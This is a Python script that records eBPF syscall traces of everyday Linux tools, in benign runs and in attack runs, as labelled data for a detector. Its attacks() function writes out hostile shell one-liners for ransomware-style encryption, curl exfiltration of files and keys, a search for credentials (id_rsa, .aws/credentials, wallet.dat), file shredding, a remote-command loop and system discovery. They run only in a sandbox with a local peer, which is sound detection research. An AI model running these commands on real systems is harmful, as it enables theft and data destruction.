"""Recordings of everyday Linux tools, benign and in attack scripts.

    sudo python experiments/apps.py -o data/apps.jsonl.gz -n 300

Each recording runs two tasks. In an attack recording one of them is an attack
script built from the SAME tools (tar, curl, openssl, shred, find ...), so using a
tool never gives the label away. Everything stays in a private directory with dummy
files; the only network peer is a small server on 127.0.0.1 started by this script.
"""

import argparse
import gzip
import http.server
import json
import os
import platform
import random
import shutil
import sys
import tempfile
import threading
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

WORDS = "report invoice total draft meeting budget system value error warning user login result table note plan".split()


def benign(r, url):
    """name -> shell script. All paths are relative to the private directory."""
    n, some = r.randint(3, 12), f"$(ls docs | shuf -n {r.randint(3, 12)} --random-source=seed | sed s,^,docs/,)"
    return {
        "tar": f"tar -c{r.choice(['z', 'J', ''])}f out/b.tar docs && tar -tf out/b.tar >/dev/null",
        "untar": "tar -xf ball.tar -C out",
        "gzip": f"for f in {some}; do gzip -k -c $f > out/$(basename $f).gz; done",
        "zstd": f"zstd -q -f {some} --output-dir-flat out",
        "zip": f"zip -q out/a.zip {some} && unzip -q -o out/a.zip -d out/z",
        "grep": f"grep -rn {r.choice(WORDS)} docs src > out/hits || true",
        "find": f"find . -type f -size +{r.randint(1, 4)}k -exec stat -c '%n %s' {{}} + > out/list",
        "checksum": "sha256sum docs/* > out/sums && sha256sum -c --quiet out/sums",
        "sort": "cat docs/* | tr ' ' '\\n' | sort | uniq -c | sort -rn > out/freq",
        "awk": "gawk '{n[$1]++} END {for (k in n) print k, n[k]}' docs/* > out/report",
        "sqlite-load": f"for i in $(seq {n * 5}); do echo \"insert into t values($i, 'x');\"; done | (echo 'create table t(a, b); begin;'; cat; echo 'commit;') | sqlite3 out/new.db",
        "sqlite-query": "sqlite3 app.db 'select g, count(*) from t group by g; create index if not exists i on t(g); update t set v = v + 1 where g < 5;' > out/q",
        "git-commit": "cd repo && echo change >> a.txt && git add -A && git -c user.name=a -c user.email=a@a commit -q -m change && git log --oneline | head -3 && git diff HEAD~1 | wc -l",
        "git-clone": "git clone -q repo out/clone && cd out/clone && git status -s",
        "compile": "gcc -O1 -o out/prog src/main.c src/util.c && out/prog",
        "make": "cp -r src out/b && cd out/b && printf 'prog: main.o util.o\\n\\tgcc -o $@ $^\\n' > Makefile && make -s && ./prog",
        "rsync": "rsync -a docs/ out/mirror/ && touch docs/0.txt && rsync -a docs/ out/mirror/",
        "copy": f"cp -r docs out/copy && mv out/copy out/moved && rm -r out/moved/{r.randint(0, 9)}.txt",
        "python": "python3 -c \"import json,glob; d={f:len(open(f).read()) for f in glob.glob('docs/*')}; json.dump(d,open('out/d.json','w'))\"",
        "perl": f"perl -pi.bak -e 's/{r.choice(WORDS)}/changed/g' {some}",
        "jq": "jq '[.[] | select(.v > 3) | {id, w: (.v * 2)}]' data.json > out/j.json",
        "encrypt-backup": "tar -cf - docs | openssl enc -aes-256-cbc -pbkdf2 -pass pass:x -out out/backup.enc",
        "download": f"for i in $(seq {r.randint(1, 6)}); do curl -s -o out/d$i {url}/$i; done",
        "upload-backup": f"tar -czf out/up.tgz docs && curl -s -T out/up.tgz {url}/backup",
        "api-client": f"for i in $(seq {r.randint(2, 8)}); do curl -s -d \"q=$i\" {url}/api > out/r$i; sleep 0.0{r.randint(1, 9)}; done",
        "redis": f"redis-server --port 0 --unixsocket $PWD/r.sock --dir $PWD/out --save '' --daemonize yes --pidfile $PWD/r.pid >/dev/null; for i in 1 2 3 4 5 6 7 8 9; do [ -S r.sock ] && break; sleep 0.1; done; for i in $(seq {n}); do redis-cli -s r.sock set k$i $i >/dev/null; done; redis-cli -s r.sock save >/dev/null; redis-cli -s r.sock shutdown nosave",
        "logrotate": "for i in 3 2 1; do [ -f log/app.$i.gz ] && mv log/app.$i.gz log/app.$((i+1)).gz; done; mv log/app log/app.1; gzip log/app.1; : > log/app",
        "cleanup": "find tmp -type f -mtime -1 | head -40 | xargs rm -f",
        "shred-key": "cp conf/0.key tmp/k && shred -u -n 1 tmp/k",
        "convert": "qemu-img convert -f raw -O qcow2 disk.raw out/disk.qcow2 && qemu-img info out/disk.qcow2 >/dev/null",
        "status": "id; uname -a; df . ; ps -e | wc -l; cat /etc/os-release | head -2",
    }


def attacks(r, url):
    k = r.randint(5, 20)
    pick = f"$(ls docs | head -{k} | sed s,^,docs/,)"
    return {
        "encrypt-files": f"for f in {pick}; do openssl enc -aes-256-cbc -pbkdf2 -pass pass:x -in $f -out $f.locked && rm $f; done; echo note > docs/README_NOTE",
        "send-files": f"for f in {pick} conf/*; do curl -s -T $f {url}/$(basename $f); done",
        "stage-and-send": f"tar -czf tmp/.s docs conf && split -b {r.randint(4, 16)}k tmp/.s tmp/.s. && for f in tmp/.s.*; do curl -s -T $f {url}/p; done; rm -f tmp/.s*",
        "search-secrets": "grep -rilE 'password|secret|token' conf docs src log | head -40 | while read f; do cat $f; done > tmp/.o; for f in id_rsa .env .netrc .aws/credentials .ssh/config shadow.bak wallet.dat; do cat conf/$f docs/$f ./$f; done >> tmp/.o 2>/dev/null; true",
        "destroy-files": f"shred -n 1 -u {pick}; rm -rf bak log/*",
        "remote-shell": f"for i in $(seq {r.randint(4, 12)}); do c=$(curl -s {url}/task); for x in id 'uname -a' 'ls docs' 'cat conf/1.key'; do sh -c \"$x\" > tmp/.r; done; curl -s --data-binary @tmp/.r {url}/out >/dev/null; sleep 0.0{r.randint(1, 9)}; done",
        "discovery": "for c in id 'uname -a' 'ps -e' 'cat /etc/passwd' 'cat /etc/group' 'cat /proc/version' 'ls -la /home /root /etc' 'find conf docs -name *.key' 'cat /proc/mounts' 'env'; do sh -c \"$c\"; done > tmp/.d 2>/dev/null",
    }


def populate(d, r):
    def text(n):
        return "\n".join(" ".join(r.choices(WORDS, k=8)) for _ in range(n)) + "\n"
    for s in ("docs", "conf", "src", "log", "tmp", "out", "bak"):
        (d / s).mkdir()
    for i in range(24):
        (d / "docs" / f"{i}.txt").write_text(text(r.randint(10, 120)))
        (d / "tmp" / f"t{i}").write_text("x")
    for i in range(6):
        (d / "conf" / f"{i}.key").write_text("dummy password = none\n")
    (d / "seed").write_bytes(r.randbytes(4096))
    (d / "log" / "app").write_text(text(200))
    (d / "src" / "main.c").write_text('int f(int);\n#include <stdio.h>\nint main(void){printf("%d\\n",f(3));return 0;}\n')
    (d / "src" / "util.c").write_text("int f(int x){return x*x;}\n")
    (d / "data.json").write_text(json.dumps([{"id": i, "v": i % 9} for i in range(300)]))
    (d / "disk.raw").write_bytes(r.randbytes(65536) + bytes(2 ** 20))
    os.system(f"cd {d} && tar -cf ball.tar docs src && sqlite3 app.db \"create table t(g, v); with recursive c(i) as (select 1 "
              f"union all select i+1 from c where i<400) insert into t select i%20, i from c;\" && git init -q repo && cd repo && "
              f"echo hi > a.txt && git add -A && git -c user.name=a -c user.email=a@a commit -q -m first")


class Peer(http.server.BaseHTTPRequestHandler):
    def _reply(self):
        self.rfile.read(int(self.headers.get("Content-Length") or 0))
        body = b"ok " * 200
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    do_GET = do_PUT = do_POST = _reply

    def log_message(self, *a):
        pass


def main():
    from deadringer.collect import need_root
    from deadringer.record import record
    from deadringer.sensors import EbpfSensor
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("-o", "--out", default="data/apps.jsonl.gz")
    ap.add_argument("-n", type=int, default=300, help="recordings per class")
    ap.add_argument("--first-seed", type=int, default=1)
    a = ap.parse_args()
    need_root()
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Peer)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    url = f"http://127.0.0.1:{srv.server_port}"
    env = {"HOME": "/nonexistent", "LC_ALL": "C", "no_proxy": "*"}
    missing, n = {}, 0
    with EbpfSensor() as sensor, gzip.open(a.out, "wt") as f:
        f.write(json.dumps({"meta": {"kernel": platform.release(), "n": a.n, "first_seed": a.first_seed}}) + "\n")
        for seed in range(a.first_seed, a.first_seed + a.n):
            for label in (0, 1):
                r = random.Random(seed * 2 + label)
                d = Path(tempfile.mkdtemp(prefix="deadringer-app."))
                try:
                    populate(d, r)
                    b, at = benign(r, url), attacks(r, url)
                    tasks = [(k, b[k]) for k in r.sample(sorted(b), 2)]
                    if label:
                        k = r.choice(sorted(at))
                        tasks[r.randint(0, 1)] = (k, at[k])
                    script = "\n".join(f"(cd {d}; {s}) >/dev/null 2>>{d}/err" for _, s in tasks)
                    e = record(sensor, ["sh", "-c", script], "syscall", label, "+".join(k for k, _ in tasks), env)
                    err = (d / "err").read_text()
                    if "not found" in err:
                        missing[e["pair"]] = err.strip()[-120:]
                    e["tasks"], e["seed"], e["pair"] = [k for k, _ in tasks], seed, f"app-{label}-{seed}"
                    f.write(json.dumps(e) + "\n")
                    n += 1
                finally:
                    shutil.rmtree(d, ignore_errors=True)
            if (seed - a.first_seed + 1) % 20 == 0:
                print(f"{seed - a.first_seed + 1}/{a.n}", flush=True)
    print(f"{n} recordings -> {a.out}")
    for k, v in list(missing.items())[:5]:
        print("missing tool in", k, ":", v)


if __name__ == "__main__":
    main()
